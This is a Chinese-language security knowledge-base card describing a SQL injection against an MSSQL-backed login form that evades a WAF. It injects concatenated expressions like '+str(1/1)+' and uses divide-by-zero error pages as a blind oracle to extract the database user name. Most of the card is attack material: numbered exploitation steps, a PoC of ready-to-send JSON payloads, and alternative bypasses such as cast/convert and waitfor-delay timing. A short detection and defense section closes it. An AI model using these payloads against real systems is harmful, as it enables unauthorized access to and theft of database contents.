---
id: web-generic-sqli-mssql-login-str-divzero-expression-waf-bypass
title: MSSQL 登录框 WAF 拦 or 1=1 时的表达式拼接绕过：'+str(1/1)+' 探测与 str(1/(x-N)) 除零报错盲注出 user
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-string-concat-expression-waf-bypass-divzero-error-blind
tags:
- sqli
- mssql
- waf-bypass
- error-based
- blind
- divide-by-zero
- string-concatenation
- login
- aspx
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1053
  verified_at: '2026-12-10T21:32:16+08:00'
  notes: 已对照原文全文及15张图片逐项核对：两态响应、admin or 1=1 被拦截、str(1/1) 正常与 str(1/0) 报错、len(user)=3、ascii 100/98/111 得 dbo 均与原文一致；未在本机复现
url: /docs/web/generic/sqli/web-generic-sqli-mssql-login-str-divzero-expression-waf-bypass/
draft: false
kb_aliases:
- str(1/1) 绕过
- 表达式拼接注入
- MSSQL 除零报错盲注
- str(1/(len(user)-N))
- ascii(substring) 逐字符除零
- 登录框 WAF bypass
---

## 一句话结论

MSSQL 登录参数被拼进单引号字符串、经典 `or 1=1` 被 WAF 拦截时，可在字符串拼接上下文直接注入算术表达式 `'+str(1/1)+'`（全程不需要 or/and/等号）让数据库求值；再把条件做进除数，用 `str(1/(len(user)-N))`、`str(1/(ascii(substring(user,P,1))-C))` 以「除零报错页 vs 正常登录失败页」为布尔 oracle，盲注出当前数据库用户名（本例为 `dbo`）。

## 原理

- **注入上下文与两态响应**：登录请求 JSON 的 `name` 字段被拼进 `name='<输入>' and pwd=...` 形式的 MSSQL 查询。输入单个 `'` 会破坏字面量（剩余 SQL 的引号变成新字符串起点）导致语法错误，应用返回统一错误页「系统繁忙，请稍后重试」；输入 `''` 是字面量内的转义引号，SQL 合法，只返回「账号或密码输入错误」。两种响应可区分，说明错误可观察且注入成立；aspx 站点加 `--` 注释可用，指纹指向 MSSQL。
- **WAF 拦的是经典布尔特征**：`admin' or'1'=1` 被拦截，说明规则针对 `or`/`and`/等号与引号的组合。但注入点在字符串拼接上下文——MSSQL 的 `+` 既是算术加法又是字符串连接，`'admin'+str(1/1)+''` 会先求值 `str(1/1)` 再拼接，整句仍是合法 SQL，因此绕过了只识别布尔关键词的 WAF。
- **除零构造二元信号**：`str()` 把数值转成 varchar 才能与字符串用 `+` 连接；`1/1=1` 正常，`1/0` 触发除零错误（Divide by zero error encountered）进入错误页。于是「表达式是否除零」成为一个稳定的布尔信道。
- **条件盲注**：`str(1/(len(user)-N))` 在 `len(user)=N` 时除数为 0 报错，否则整数除法得到 0/±1 等正常返回；`str(1/(ascii(substring(user,P,1))-C))` 在目标字符 ASCII 等于 C 时报错，否则正常。错误页/正常页即真假，逐位枚举即可还原 `user`。
- **长度判定**：减数 N 从 1 递增，首个使 `len(user)-N=0`（除零报错）的 N 即长度，本例 N=3 得 `len(user)=3`，与 `dbo` 一致。

## 触发条件

- MSSQL 数据库，登录/查询参数以单引号字符串拼接进 SQL。
- 应用对「SQL 执行异常」与「业务失败」返回可区分响应（文案/状态码/长度不同）。
- WAF 拦截经典布尔注入（or/and/等号组合），但放行 `str()`、`/`、`len()`、`ascii()`、`substring()`、`+` 与单引号；数据库账号可调用这些内置函数（默认均可）。

## 利用步骤

1. 探测注入：`name=admin'` 报错（系统繁忙），`name=admin''` 正常（账号或密码错误）→ 单引号闭合且错误可观察。
2. 判断 DBMS：aspx 站点、`--` 注释可用 → 大概率 MSSQL。
3. 常规绕过失败：`admin' or'1'=1` 被 WAF 拦截。
4. 校准表达式信道：`admin'+str(1/1)+'` 正常返回、`admin'+str(1/0)+'` 报错 → 除零布尔信道成立。
5. 判长度：递增 N 发送 `admin'+str(1/(len(user)-N))+'`，首个报错的 N 即 `len(user)`（本例 3）。
6. 逐字符提取：对位置 P 与候选 ASCII 值 C 发送 `admin'+str(1/(ascii(substring(user,P,1))-C))+'`，报错即命中；原文依次得到 100→d、98→b、111→o，拼出 `dbo`。
7. 自动化：用 Burp Intruder/脚本按响应差异对 N、P、C 枚举（原文为逐步手工尝试）。

## PoC

```http
POST /<login-endpoint> HTTP/1.1
Content-Type: application/json

{"name":"admin'","pwd":"password","level":"1"}                        -> 系统繁忙（语法错误）
{"name":"admin''","pwd":"password","level":"1"}                       -> 账号或密码输入错误（正常失败）
{"name":"admin' or'1'=1","pwd":"password","level":"1"}                -> WAF 拦截
{"name":"admin'+str(1/1)+'","pwd":"password","level":"1"}             -> 正常失败（表达式求值成功）
{"name":"admin'+str(1/0)+'","pwd":"password","level":"1"}             -> 系统繁忙（除零报错）

# 长度：N=1、2 正常，N=3 首次报错 => len(user)=3
{"name":"admin'+str(1/(len(user)-3))+'","pwd":"password","level":"1"} -> 系统繁忙

# 逐字符（前缀只需是不存在的用户名，原文此处用 ga 亦不影响）
{"name":"admin'+str(1/(ascii(substring(user,1,1))-100))+'","pwd":"a","level":"0"} -> 报错，第 1 位 d
{"name":"admin'+str(1/(ascii(substring(user,2,1))-98))+'","pwd":"a","level":"0"}  -> 报错，第 2 位 b
{"name":"admin'+str(1/(ascii(substring(user,3,1))-111))+'","pwd":"a","level":"0"} -> 报错，第 3 位 o
```

## 变体与关联

- **同族除零 oracle**：Oracle 登录框用 `1/(ascii(x)-guess) like 1` 把命中映射为 ORA-01476 报错（[[web-generic-sqli-oracle-login-error-diff-divzero-ascii-blind]]）；MySQL 用 `1/(case when 条件 then 1 else 0 end)` 取 NULL（[[web-generic-sqli-division-null-boolean-oracle-like-binary]]）或 `1/(expr-N)`（[[web-generic-sqli-function-blocked-datadir-division-boolean-blind]]）；达梦用 `1/0` 与 `exp(710)`（[[web-generic-sqli-dameng-dmsql-error-boolean-oob-systables]]）。本卡差异在 MSSQL：`+` 字符串拼接上下文 + `str()` 包裹，不需要 or/and/等号，专门针对拦布尔关键词的 WAF。
- **MSSQL 同上下文变体**：用 `if+len(user)=N+waitfor+delay'0:0:2` 走时间盲注，同样靠 `+` 拼接（[[web-generic-sqli-mssql-waitfor-quote-reuse-like-length-limit]]）。
- **MSSQL 报错型替代**：`CONVERT(int, @@VERSION)`、`1/DB_NAME()` 等直接带出数据（[[web-generic-sqli-aspnet-webforms-report-txtwhere-mssql]]、[[web-generic-sqli-dotnet-handler-mssql-param-concat-version]]）。
- 若 `str()` 被拦可换 `cast(1/(...) as varchar)`、`convert(varchar,1/(...))`；若除零差异被应用统一吞掉，退回 `if(len(user)=N) waitfor delay` 时间信道。
- 原文由 AI 模型枚举了十余种绕过思路，仅表达式拼接成功——说明 WAF 规则集放行了函数与运算符组合，只覆盖了经典布尔 payload。

## 检测与防御

- **检测**：登录/查询参数中出现 `'+str(`、`str(1/`、`ascii(substring(`、`len(user)` 等组合；同一参数短时间大量请求且括号内数字递增/枚举；响应在「系统繁忙」与「账号或密码错误」两类文案间交替；JSON 请求体中引号+加号+函数调用的密度异常。
- **防御**：参数化查询/预编译根治；数据库异常与认证失败统一返回同一文案与状态码，关闭详细错误回显，破坏两态 oracle；WAF 在解码后对「引号闭合+加号拼接+内置函数」的表达式注入做语义检测（仅拦 or/and/等号会被本手法绕过）；数据库最小权限。
